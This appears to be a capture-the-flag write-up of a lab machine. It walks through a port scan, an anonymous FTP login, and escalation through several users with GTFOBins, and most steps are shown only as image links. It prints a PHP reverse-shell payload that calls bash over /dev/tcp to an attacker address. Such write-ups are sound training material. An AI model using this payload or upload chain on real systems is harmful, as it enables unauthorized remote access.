![image](https://github.com/user-attachments/assets/f05c3f02-3e73-4463-8ec8-7bbcb61cff5a)

We start deploying the machine:
 
![image](https://github.com/user-attachments/assets/a2e26efd-cadb-479e-b77d-bc029d8035b2)

After we deploy the machine, we proceed with a ping to check the connection, and the scan of open ports to check for vulnerabilities.
 
![image](https://github.com/user-attachments/assets/e4698e99-1041-41b2-a98a-57067248d626)

We see that the open ports are 21 and 80, let’s check port 80.
 
![image](https://github.com/user-attachments/assets/38816483-4bcd-4142-bd2b-c0c03b97132a)

We didn’t find anything there, let’s check the version of the ftp.
 
![image](https://github.com/user-attachments/assets/241b3196-cb65-4caf-bc1a-ddabf0d2f601)

We found all of this links and the version of the ftp, let’s check if that version has any known vulnerabilities. It says to try to connect using common log users as admin, anonymous… Let’s try.
 
![image](https://github.com/user-attachments/assets/fd8397ac-7423-4537-9e28-4e25ceb79e97)

It works, now we will just upload a reverse shell 
<?php
exec("/bin/bash -c 'bash -i >& /dev/tcp/172.17.0.1/443 0>&1'");
?>
to the upload directory and execute it to get access.
 
![image](https://github.com/user-attachments/assets/c2477d41-6468-464d-a684-35b1dfa128d0)

![image](https://github.com/user-attachments/assets/5986126d-b647-4ddb-b98c-7d2625f1e406)
 
Just start listening and click on the link.
 
![image](https://github.com/user-attachments/assets/838559c2-c4af-4250-86d7-1766d49779ef)

We’re in, now let’s set the terminal and escalate.
 
![image](https://github.com/user-attachments/assets/445e59dd-54c8-4661-912e-757913a2946c)

![image](https://github.com/user-attachments/assets/53217440-5fbe-4c38-9593-544e4675e832)

![image](https://github.com/user-attachments/assets/90ebb58a-0705-445c-a4ed-defea0fe2c7a)
 
Use GTFO bins
 
![image](https://github.com/user-attachments/assets/e5fb2307-c619-4f3a-bfaf-272a9ae422a7)

![image](https://github.com/user-attachments/assets/d8286ae7-a0fd-4623-8ead-f20dba0abbe5)
 
Keep escalating.
 
![image](https://github.com/user-attachments/assets/9c81449b-96f7-4b82-b0e5-a1eaa3f13bd8)

Same, go to GTFO bins
 
![image](https://github.com/user-attachments/assets/051e0aef-ec4b-4977-a79c-145c409f3b02)

![image](https://github.com/user-attachments/assets/dc0d45a1-0ab4-4f2e-ad11-06e30322a8f7)
 
Now we’re Gladys, let’s keep escalating.
 
![image](https://github.com/user-attachments/assets/288b0689-9dd4-4b12-b3d7-aa4adc991635)

GTFO bins again.
 
![image](https://github.com/user-attachments/assets/b51b5c4a-f7e1-4091-97fd-871d607a5cb3)

![image](https://github.com/user-attachments/assets/fdb83abd-ca45-4d56-960c-24224cf39aac)

![image](https://github.com/user-attachments/assets/b8948188-6be7-4684-be3f-43dc2f52fd0a)

 
 



